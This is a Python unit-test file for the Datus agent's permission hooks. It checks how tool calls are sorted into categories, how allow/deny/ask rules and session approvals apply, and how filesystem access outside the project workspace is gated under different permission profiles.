# Copyright 2025-present DatusAI, Inc.
# Licensed under the Apache License, Version 2.0.
# See http://www.apache.org/licenses/LICENSE-2.0 for details.

"""Tests for the permission hooks module."""

import asyncio
import json
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock

import pytest

from datus.api.services.action_sse_converter import action_to_sse_event
from datus.cli.execution_state import InteractionBroker
from datus.configuration.agent_config import AgentConfig
from datus.tools.func_tool.semantic_model_editing_tools import SemanticModelEditingTools
from datus.tools.func_tool.semantic_plan_file_tools import SemanticPlanFileTools
from datus.tools.permission import permission_hooks as permission_hooks_module
from datus.tools.permission.permission_config import (
    PermissionConfig,
    PermissionLevel,
    PermissionRule,
    SqlStatementRules,
)
from datus.tools.permission.permission_hooks import (
    CompositeHooks,
    FilesystemPolicy,
    PermissionDeniedException,
    PermissionHooks,
)
from datus.tools.permission.permission_manager import PermissionManager
from datus.tools.permission.profiles import get_profile
from datus.tools.registry.tool_registry import ToolRegistry
from tests.unit_tests.semantic_plan_support import plan_writer


@pytest.fixture
def mock_broker():
    """Create a mock InteractionBroker."""
    return MagicMock(spec=InteractionBroker)


class TestPermissionDeniedException:
    """Tests for PermissionDeniedException."""

    def test_exception_creation(self):
        """Test creating exception with message."""
        exc = PermissionDeniedException("Test error")
        assert str(exc) == "Test error"

    def test_exception_with_category_and_name(self):
        """Test exception includes tool category and name."""
        exc = PermissionDeniedException("Tool denied", tool_category="db_tools", tool_name="execute_sql")
        assert exc.tool_category == "db_tools"
        assert exc.tool_name == "execute_sql"


class TestCompositeHooks:
    """Tests for CompositeHooks."""

    def test_composite_hooks_filters_none(self):
        """Test that None values are filtered from hooks list."""
        hook1 = MagicMock()
        hook2 = None
        hook3 = MagicMock()

        composite = CompositeHooks([hook1, hook2, hook3])
        assert len(composite.hooks_list) == 2
        assert hook1 in composite.hooks_list
        assert hook3 in composite.hooks_list

    @pytest.mark.asyncio
    async def test_on_tool_start_calls_all_hooks(self):
        """Test on_tool_start calls all hooks."""
        hook1 = MagicMock()
        hook1.on_tool_start = AsyncMock()
        hook2 = MagicMock()
        hook2.on_tool_start = AsyncMock()

        composite = CompositeHooks([hook1, hook2])

        context = MagicMock()
        agent = MagicMock()
        tool = MagicMock()

        await composite.on_tool_start(context, agent, tool)

        hook1.on_tool_start.assert_awaited_once_with(context, agent, tool)
        hook2.on_tool_start.assert_awaited_once_with(context, agent, tool)

    @pytest.mark.asyncio
    async def test_on_tool_end_calls_all_hooks(self):
        """Test on_tool_end calls all hooks."""
        hook1 = MagicMock()
        hook1.on_tool_end = AsyncMock()
        hook2 = MagicMock()
        hook2.on_tool_end = AsyncMock()

        composite = CompositeHooks([hook1, hook2])

        context = MagicMock()
        agent = MagicMock()
        tool = MagicMock()
        result = {"success": True}

        await composite.on_tool_end(context, agent, tool, result)

        hook1.on_tool_end.assert_awaited_once_with(context, agent, tool, result)
        hook2.on_tool_end.assert_awaited_once_with(context, agent, tool, result)

    @pytest.mark.asyncio
    async def test_on_tool_start_propagates_hook_exception(self):
        """Exception from first hook propagates; second hook is NOT called."""
        hook1 = MagicMock()
        hook1.on_tool_start = AsyncMock(side_effect=RuntimeError("hook1 failed"))
        hook2 = MagicMock()
        hook2.on_tool_start = AsyncMock()

        composite = CompositeHooks([hook1, hook2])
        context = MagicMock()
        agent = MagicMock()
        tool = MagicMock()

        with pytest.raises(RuntimeError, match="hook1 failed"):
            await composite.on_tool_start(context, agent, tool)

        # Second hook is never reached because the first raised
        hook2.on_tool_start.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_on_tool_end_propagates_hook_exception(self):
        """Exception from first hook propagates; second hook is NOT called."""
        hook1 = MagicMock()
        hook1.on_tool_end = AsyncMock(side_effect=ValueError("end hook error"))
        hook2 = MagicMock()
        hook2.on_tool_end = AsyncMock()

        composite = CompositeHooks([hook1, hook2])
        context = MagicMock()
        agent = MagicMock()
        tool = MagicMock()
        result = {"success": True}

        with pytest.raises(ValueError, match="end hook error"):
            await composite.on_tool_end(context, agent, tool, result)

        hook2.on_tool_end.assert_not_awaited()


class TestPermissionHooks:
    """Tests for PermissionHooks."""

    def test_initialization(self, mock_broker):
        """Test PermissionHooks initialization."""
        registry = ToolRegistry()
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
        )

        assert hooks.broker == mock_broker
        assert hooks.permission_manager == manager
        assert hooks.node_name == "chat"
        assert hooks.tool_registry is registry

    def test_get_category_and_pattern_native_tool(self, mock_broker):
        """Test category detection for native tools."""
        registry = ToolRegistry()
        manager = PermissionManager()

        # Register a tool
        tool = MagicMock()
        tool.name = "execute_sql"
        registry.register_tools("db_tools", [tool])

        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
        )

        context = MagicMock()
        context.tool_arguments = "{}"

        category, pattern = hooks._get_category_and_pattern("execute_sql", context)
        assert category == "db_tools"
        assert pattern == "execute_sql"

    def test_get_category_and_pattern_mcp_tool(self, mock_broker):
        """Test category detection for MCP tools."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        context = MagicMock()
        context.tool_arguments = "{}"

        category, pattern = hooks._get_category_and_pattern("mcp__filesystem__read_file", context)
        assert category == "mcp.filesystem"
        assert pattern == "read_file"

    def test_get_category_and_pattern_skill(self, mock_broker):
        """Test category detection for load_skill."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        context = MagicMock()
        context.tool_arguments = '{"skill_name": "sql-optimization"}'

        category, pattern = hooks._get_category_and_pattern("load_skill", context)
        assert category == "skills"
        assert pattern == "sql-optimization"

    def test_get_category_and_pattern_unknown_tool(self, mock_broker):
        """Test category detection for unknown tools."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        context = MagicMock()
        context.tool_arguments = "{}"

        category, pattern = hooks._get_category_and_pattern("unknown_tool", context)
        assert category == "tools"
        assert pattern == "unknown_tool"

    def test_parse_tool_args_valid_json(self, mock_broker):
        """Test parsing valid JSON tool arguments."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        context = MagicMock()
        context.tool_arguments = '{"key": "value", "number": 42}'

        result = hooks._parse_tool_args(context)
        assert result == {"key": "value", "number": 42}

    def test_parse_tool_args_invalid_json(self, mock_broker):
        """Test parsing invalid JSON returns empty dict."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        context = MagicMock()
        context.tool_arguments = "not valid json"

        result = hooks._parse_tool_args(context)
        assert result == {}

    def test_parse_tool_args_dict_input(self, mock_broker):
        """Test parsing dict input returns as-is."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        context = MagicMock()
        context.tool_arguments = {"key": "value"}

        result = hooks._parse_tool_args(context)
        assert result == {"key": "value"}

    @pytest.mark.asyncio
    async def test_on_tool_start_allow(self, mock_broker):
        """Test on_tool_start allows tool when permission is ALLOW."""
        # Create config that allows db_tools
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
        )

        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        # Should not raise any exception
        await hooks.on_tool_start(context, agent, tool)

        # ALLOW permission: broker.request must never be invoked to prompt the
        # user. `mock_broker.assert_not_called()` only checks the mock itself as
        # a callable — `mock_broker.request(...)` would slip past it silently.
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_on_tool_start_deny(self, mock_broker):
        """Test on_tool_start raises exception when permission is DENY."""
        # Create config that denies db_tools
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[
                PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.DENY),
            ],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
        )

        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        # Should raise PermissionDeniedException
        with pytest.raises(PermissionDeniedException) as exc_info:
            await hooks.on_tool_start(context, agent, tool)

        assert "execute_sql" in str(exc_info.value)
        assert exc_info.value.tool_category == "db_tools"
        assert "PERMISSION_DENIED" in str(exc_info.value)
        assert "STOP retrying this tool" in str(exc_info.value)
        assert "run /profile to open the profile picker" in str(exc_info.value)
        assert "arrow keys" in str(exc_info.value)

    def test_initialization_default_proxied_tool_names_is_none(self, mock_broker):
        """``proxied_tool_names`` defaults to ``None`` for back-compat callers."""
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=PermissionManager(),
            node_name="chat",
            tool_registry=ToolRegistry(),
        )
        assert hooks.proxied_tool_names is None

    @pytest.mark.asyncio
    async def test_on_tool_start_skips_check_for_proxied_tool(self, mock_broker):
        """Proxied tools bypass permission checking even when DENY would normally fire.

        The external caller (e.g. ``print_mode`` stdin protocol) is responsible
        for secondary confirmation, so the agent must not double-check.
        """
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[
                PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.DENY),
            ],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        proxied = {"execute_sql"}
        manager = PermissionManager(global_config=config)
        check_spy = MagicMock(wraps=manager.check_permission)
        manager.check_permission = check_spy  # type: ignore[assignment]

        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            proxied_tool_names=proxied,
        )

        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        # No exception even though the profile says DENY for db_tools.*.
        await hooks.on_tool_start(context, agent, tool)

        # Permission lookup must not happen at all for proxied tools.
        check_spy.assert_not_called()
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_on_tool_start_skips_check_for_proxied_ask_without_broker(self, mock_broker):
        """An ASK-rule proxied tool also bypasses — broker must not be touched."""
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[
                PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.ASK),
            ],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            proxied_tool_names={"execute_sql"},
        )

        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        await hooks.on_tool_start(context, agent, tool)

        # No broker prompt despite the ASK rule.
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_on_tool_start_observes_late_proxied_set_mutation(self, mock_broker):
        """When the hook holds a shared set reference, names added AFTER
        construction also bypass permission — this is the wiring used by
        ``ChatAgenticNode._setup_permission_hooks`` together with
        ``apply_proxy_tools`` running later in ``chat_task_manager``.
        """
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[
                PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.DENY),
            ],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        shared: set = set()
        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            proxied_tool_names=shared,
        )

        # Empty set at construction → DENY still applies.
        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(context, agent, tool)

        # Simulate ``apply_proxy_tools`` running later and mutating the shared set.
        shared.add("execute_sql")

        # Now the same hook observes the name and skips permission checking.
        await hooks.on_tool_start(context, agent, tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_on_tool_start_non_proxied_tool_still_checked(self, mock_broker):
        """Tools outside ``proxied_tool_names`` follow the normal DENY behaviour."""
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[
                PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.DENY),
            ],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            # Different tool name → execute_sql should still be denied.
            proxied_tool_names={"read_file"},
        )

        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(context, agent, tool)

    @pytest.mark.asyncio
    async def test_on_tool_start_ask_with_session_approval(self, mock_broker):
        """Test on_tool_start uses session cache for ASK permission."""
        # Create config that requires ask for db_tools
        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=[
                PermissionRule(tool="db_tools", pattern="*", permission=PermissionLevel.ASK),
            ],
        )
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])

        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
        )

        # Pre-approve in session
        manager.approve_for_session("db_tools", "execute_sql")

        context = MagicMock()
        context.tool_arguments = "{}"
        agent = MagicMock()
        tool = MagicMock()
        tool.name = "execute_sql"

        # Should not raise because of session approval
        await hooks.on_tool_start(context, agent, tool)

        # ASK permission with session approval: broker.request must NOT be
        # invoked to re-prompt the user. `mock_broker.assert_not_called()` only
        # checks the mock as a callable and would not catch a child-method call.
        mock_broker.request.assert_not_called()


class TestPermissionHooksIntegration:
    """Integration tests for permission hooks with ChatAgenticNode patterns."""

    def test_mcp_tool_name_parsing(self, mock_broker):
        """Test various MCP tool name formats."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )
        context = MagicMock()
        context.tool_arguments = "{}"

        # Standard MCP format
        cat, pat = hooks._get_category_and_pattern("mcp__sqlite__read_query", context)
        assert cat == "mcp.sqlite"
        assert pat == "read_query"

        # Multi-part tool name
        cat, pat = hooks._get_category_and_pattern("mcp__filesystem__read_text_file", context)
        assert cat == "mcp.filesystem"
        assert pat == "read_text_file"

        # Complex server name
        cat, pat = hooks._get_category_and_pattern("mcp__duckdb-mftutorial__query", context)
        assert cat == "mcp.duckdb-mftutorial"
        assert pat == "query"

    def test_skill_name_extraction(self, mock_broker):
        """Test skill name extraction from tool arguments."""
        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=ToolRegistry()
        )

        # Valid skill name
        context = MagicMock()
        context.tool_arguments = '{"skill_name": "admin-tools"}'
        cat, pat = hooks._get_category_and_pattern("load_skill", context)
        assert cat == "skills"
        assert pat == "admin-tools"

        # Missing skill name
        context = MagicMock()
        context.tool_arguments = "{}"
        cat, pat = hooks._get_category_and_pattern("load_skill", context)
        assert cat == "skills"
        assert pat == "*"  # Fallback to wildcard

    def test_shared_tool_registry(self, mock_broker):
        """Test that PermissionHooks shares the same ToolRegistry instance."""
        registry = ToolRegistry()

        # Register db tools
        db_tool1 = MagicMock()
        db_tool1.name = "execute_sql"
        db_tool2 = MagicMock()
        db_tool2.name = "list_tables"
        registry.register_tools("db_tools", [db_tool1, db_tool2])

        # Register skill tools
        skill_tool = MagicMock()
        skill_tool.name = "load_skill"
        registry.register_tools("skills", [skill_tool])

        # Register filesystem tools
        fs_tool = MagicMock()
        fs_tool.name = "read_file"
        registry.register_tools("filesystem_tools", [fs_tool])

        manager = PermissionManager()
        hooks = PermissionHooks(
            broker=mock_broker, permission_manager=manager, node_name="chat", tool_registry=registry
        )

        # Verify hooks shares the same registry
        assert hooks.tool_registry is registry
        assert len(hooks.tool_registry) == 4
        assert hooks.tool_registry.get("execute_sql") == "db_tools"
        assert hooks.tool_registry.get("list_tables") == "db_tools"
        assert hooks.tool_registry.get("load_skill") == "skills"
        assert hooks.tool_registry.get("read_file") == "filesystem_tools"


class TestFilesystemZoneBranch:
    """``fs_policy`` routes filesystem_tools calls through path zones.

    INTERNAL/WHITELIST bypass the normal rule, HIDDEN falls through silently
    (the tool returns not-found), EXTERNAL forces an ASK keyed by absolute
    path so approval never leaks across targets.
    """

    def _build(self, broker, tmp_path, rules=None, *, strict=False, allowlist=None):
        registry = ToolRegistry()
        fs_tool = MagicMock()
        fs_tool.name = "read_file"
        registry.register_tools("filesystem_tools", [fs_tool])

        config = PermissionConfig(
            default_permission=PermissionLevel.ALLOW,
            rules=rules or [],
        )
        manager = PermissionManager(global_config=config)
        project = tmp_path / "proj"
        project.mkdir()
        hooks = PermissionHooks(
            broker=broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            fs_policy=FilesystemPolicy(
                root_path=project,
                current_node="chat",
                strict=strict,
                allowlist=allowlist,
            ),
        )
        return hooks, manager, project

    @pytest.mark.asyncio
    async def test_allowlisted_root_bypasses_ask(self, mock_broker, tmp_path):
        """A configured ``allow_write`` root must not prompt.

        The tool classifies it as WHITELIST and writes happily; if the hook
        still treated it as EXTERNAL, an interactive deployment would prompt on
        every DAG file and a non-interactive one would raise.
        """
        from datus.tools.func_tool.fs_path_policy import PathAllowlist

        dags = tmp_path / "dags"
        dags.mkdir()
        (dags / "job.py").write_text("x")
        hooks, _, _ = self._build(
            mock_broker,
            tmp_path,
            allowlist=PathAllowlist.from_dict({"allow_write": [str(dags)]}),
        )
        mock_broker.request = AsyncMock(return_value="n")

        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{dags / "job.py"}"}}'
        tool = MagicMock()
        tool.name = "read_file"

        await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_path_outside_allowlist_still_asks(self, mock_broker, tmp_path):
        from datus.tools.func_tool.fs_path_policy import PathAllowlist

        dags = tmp_path / "dags"
        dags.mkdir()
        hooks, _, _ = self._build(
            mock_broker,
            tmp_path,
            allowlist=PathAllowlist.from_dict({"allow_write": [str(dags)]}),
        )
        mock_broker.request = AsyncMock(return_value="a")

        target = tmp_path / "elsewhere.md"
        target.write_text("x")
        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{target}"}}'
        tool = MagicMock()
        tool.name = "read_file"

        await hooks.on_tool_start(ctx, MagicMock(), tool)
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_internal_bypasses_ask_rule(self, mock_broker, tmp_path):
        hooks, _, project = self._build(
            mock_broker,
            tmp_path,
            rules=[PermissionRule(tool="filesystem_tools", pattern="*", permission=PermissionLevel.ASK)],
        )
        ctx = MagicMock()
        ctx.tool_arguments = '{"path": "src/main.py"}'
        tool = MagicMock()
        tool.name = "read_file"
        # Even though the rule says ASK, INTERNAL zone bypasses the prompt.
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_hidden_returns_without_prompt(self, mock_broker, tmp_path):
        hooks, _, project = self._build(mock_broker, tmp_path)
        ctx = MagicMock()
        ctx.tool_arguments = '{"path": ".datus/sessions/foo.db"}'
        tool = MagicMock()
        tool.name = "read_file"
        # HIDDEN short-circuits with no broker interaction; tool layer returns
        # the uniform "File not found".
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_external_forces_ask_and_caches_by_abs_path(self, mock_broker, tmp_path):
        hooks, manager, project = self._build(mock_broker, tmp_path)
        target_dir = tmp_path / "other"
        target_dir.mkdir()
        target = target_dir / "secret.md"
        target.write_text("x")

        # Broker returns "a" (approve for session) on first call, should not be
        # called again on the second.
        mock_broker.request = AsyncMock(return_value="a")

        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{target}"}}'
        tool = MagicMock()
        tool.name = "read_file"

        await hooks.on_tool_start(ctx, MagicMock(), tool)
        assert mock_broker.request.await_count == 1

        # Second call with same abs path must NOT prompt.
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        assert mock_broker.request.await_count == 1
        # Cache key is path-keyed, not category-keyed.
        assert any(f"external::{target.resolve()}" in k for k in manager._session_approvals)

    @pytest.mark.asyncio
    async def test_external_deny_raises(self, mock_broker, tmp_path):
        hooks, _, _ = self._build(mock_broker, tmp_path)
        target = tmp_path / "other.md"
        target.write_text("x")

        mock_broker.request = AsyncMock(return_value="n")

        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{target}"}}'
        tool = MagicMock()
        tool.name = "read_file"
        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(ctx, MagicMock(), tool)

    @pytest.mark.asyncio
    @pytest.mark.parametrize("non_interactive", [False, True])
    async def test_external_symlink_rejection_uses_requested_path_for_model(
        self, mock_broker, tmp_path, non_interactive
    ):
        from datus.models.tool_preflight import tool_rejection

        hooks, _, project = self._build(mock_broker, tmp_path)
        hooks.non_interactive = non_interactive
        external_dir = tmp_path / "private-directory"
        external_dir.mkdir()
        target = external_dir / "private-target.md"
        target.write_text("x")
        link = project / "entry.md"
        link.symlink_to(target)
        mock_broker.request = AsyncMock(return_value=[["n"]])
        context = MagicMock(tool_arguments='{"path": "entry.md"}')
        tool = MagicMock()
        tool.name = "read_file"

        result = await tool_rejection(hooks, context, None, tool)

        assert result["success"] == 0
        assert "entry.md" in result["error"]
        assert external_dir.name not in result["error"]
        assert target.name not in result["error"]
        if non_interactive:
            mock_broker.request.assert_not_awaited()
        else:
            mock_broker.request.assert_awaited_once()
            (events,) = mock_broker.request.await_args.args
            assert str(target.resolve()) in events[0].content

    @pytest.mark.asyncio
    async def test_strict_external_delegates_to_tool_without_broker(self, mock_broker, tmp_path):
        """Strict policy → EXTERNAL is delegated to the tool layer (which
        returns FuncToolResult(success=0)) instead of raising. The broker is
        still never touched. Regression guard for API/gateway flows: they must
        fail fast with a readable tool-failure payload, not hang and not
        raise."""
        hooks, _, _ = self._build(mock_broker, tmp_path, strict=True)
        target = tmp_path / "elsewhere.md"
        target.write_text("x")
        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{target}"}}'
        tool = MagicMock()
        tool.name = "read_file"
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_strict_internal_still_passes(self, mock_broker, tmp_path):
        """Strict must not affect INTERNAL/WHITELIST paths — those are the
        whole point of having a workspace at all."""
        hooks, _, project = self._build(mock_broker, tmp_path, strict=True)
        (project / "hello.md").write_text("hi")
        ctx = MagicMock()
        ctx.tool_arguments = '{"path": "hello.md"}'
        tool = MagicMock()
        tool.name = "read_file"
        await hooks.on_tool_start(ctx, MagicMock(), tool)
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_strict_external_end_to_end_returns_success_0(self, mock_broker, tmp_path):
        """End-to-end contract: hook + real tool in strict mode must surface
        EXTERNAL denials as ``FuncToolResult(success=0)`` with a "strict mode"
        error message, never as an exception. Cross-component guard for the
        fix that moved the rejection from the hook (raise) to the tool
        (success=0)."""
        from datus.tools.func_tool.filesystem_tools import FilesystemFuncTool

        project = tmp_path / "proj"
        project.mkdir()
        external = tmp_path / "outside.md"
        external.write_text("secret")

        registry = ToolRegistry()
        fs_tool = MagicMock()
        fs_tool.name = "read_file"
        registry.register_tools("filesystem_tools", [fs_tool])

        manager = PermissionManager(global_config=PermissionConfig(default_permission=PermissionLevel.ALLOW, rules=[]))
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            fs_policy=FilesystemPolicy(root_path=project, current_node="chat", strict=True),
        )
        tool = FilesystemFuncTool(root_path=str(project), current_node="chat", strict=True)

        # 1. Hook must not raise and must not prompt.
        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{external}"}}'
        hook_tool = MagicMock()
        hook_tool.name = "read_file"
        await hooks.on_tool_start(ctx, MagicMock(), hook_tool)
        mock_broker.request.assert_not_called()

        # 2. Tool layer produces the success=0 payload with the strict-mode message.
        read_result = tool.read_file(str(external))
        assert read_result.success == 0
        assert read_result.error.startswith("Path outside workspace is not allowed in strict mode:")
        assert str(external) in read_result.error

        write_result = tool.write_file(str(external), "new content")
        assert write_result.success == 0
        assert write_result.error.startswith("Path outside workspace is not allowed in strict mode:")
        assert str(external) in write_result.error

        # Guardrail: the external file was not actually touched.
        assert external.read_text() == "secret"

    @pytest.mark.asyncio
    async def test_external_broker_close_propagates(self, mock_broker, tmp_path):
        """A closed broker is a run failure, distinct from a user's refusal."""
        from datus.cli.execution_state import InteractionCancelled

        hooks, _, _ = self._build(mock_broker, tmp_path)
        target = tmp_path / "cancel.md"
        target.write_text("x")
        mock_broker.request = AsyncMock(side_effect=InteractionCancelled())

        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{target}"}}'
        tool = MagicMock()
        tool.name = "read_file"
        with pytest.raises(InteractionCancelled):
            await hooks.on_tool_start(ctx, MagicMock(), tool)

    @pytest.mark.asyncio
    async def test_external_broker_unexpected_error_propagates(self, mock_broker, tmp_path):
        """Preserve the cause so a broker failure cannot become a recoverable denial."""
        hooks, _, _ = self._build(mock_broker, tmp_path)
        target = tmp_path / "boom.md"
        target.write_text("x")
        mock_broker.request = AsyncMock(side_effect=RuntimeError("broker explosion"))

        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{target}"}}'
        tool = MagicMock()
        tool.name = "read_file"
        with pytest.raises(RuntimeError, match="broker explosion"):
            await hooks.on_tool_start(ctx, MagicMock(), tool)

    @pytest.mark.asyncio
    async def test_legacy_null_fs_policy_preserves_rules(self, mock_broker, tmp_path):
        """Without fs_policy, behavior must match the pre-refactor contract
        (rules drive everything). Regression guard for existing tests."""
        registry = ToolRegistry()
        fs_tool = MagicMock()
        fs_tool.name = "read_file"
        registry.register_tools("filesystem_tools", [fs_tool])
        manager = PermissionManager(
            global_config=PermissionConfig(
                default_permission=PermissionLevel.ALLOW,
                rules=[
                    PermissionRule(tool="filesystem_tools", pattern="read_file", permission=PermissionLevel.DENY),
                ],
            )
        )
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            fs_policy=None,
        )
        ctx = MagicMock()
        # Path is INTERNAL-looking, but without fs_policy we do not short-circuit.
        ctx.tool_arguments = '{"path": "src/main.py"}'
        tool = MagicMock()
        tool.name = "read_file"
        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(ctx, MagicMock(), tool)


class TestFilesystemZoneProfileMatrix:
    """``_handle_filesystem_zone`` now reads ``active_profile`` and the
    tool name to enforce the read/write × profile matrix documented in
    ``datus/tools/permission/profiles.py``.

    Key invariants exercised below:

    * ``normal × INTERNAL × write`` falls back to rule lookup → ``default=ASK``
      (so the LLM cannot silently edit project files under the safe profile).
    * ``dangerous × EXTERNAL`` (interactive) bypasses the ASK gate.
    * ``non_interactive=True`` short-circuits before ``dangerous`` is even
      consulted — workflow flows must never inherit the dangerous bypass.
    """

    def _build(
        self,
        broker,
        tmp_path,
        *,
        profile="normal",
        rules=None,
        registered_tools=("read_file", "write_file", "edit_file", "glob", "grep"),
        non_interactive=False,
        strict=False,
    ):
        registry = ToolRegistry()
        fs_tools = []
        for name in registered_tools:
            mock_tool = MagicMock()
            mock_tool.name = name
            fs_tools.append(mock_tool)
        for tool in fs_tools:
            category = "semantic_tools" if "_osi_" in tool.name else "filesystem_tools"
            registry.register_tools(category, [tool])

        config = PermissionConfig(
            default_permission=PermissionLevel.ASK,
            rules=rules or [],
        )
        manager = PermissionManager(global_config=config, active_profile=profile)
        project = tmp_path / "proj"
        project.mkdir()
        hooks = PermissionHooks(
            broker=broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            fs_policy=FilesystemPolicy(root_path=project, current_node="chat", strict=strict),
            non_interactive=non_interactive,
        )
        return hooks, manager, project

    @staticmethod
    def _ctx_for(path):
        ctx = MagicMock()
        ctx.tool_arguments = f'{{"path": "{path}"}}'
        return ctx

    @staticmethod
    def _tool(name):
        tool = MagicMock()
        tool.name = name
        return tool

    # --------------------------------------------------------------- INTERNAL
    @pytest.mark.parametrize("profile", ["normal", "auto", "dangerous"])
    @pytest.mark.asyncio
    async def test_internal_read_bypasses_all_profiles(self, mock_broker, tmp_path, profile):
        """Reading project-internal files never prompts, regardless of profile."""
        hooks, _, project = self._build(mock_broker, tmp_path, profile=profile)
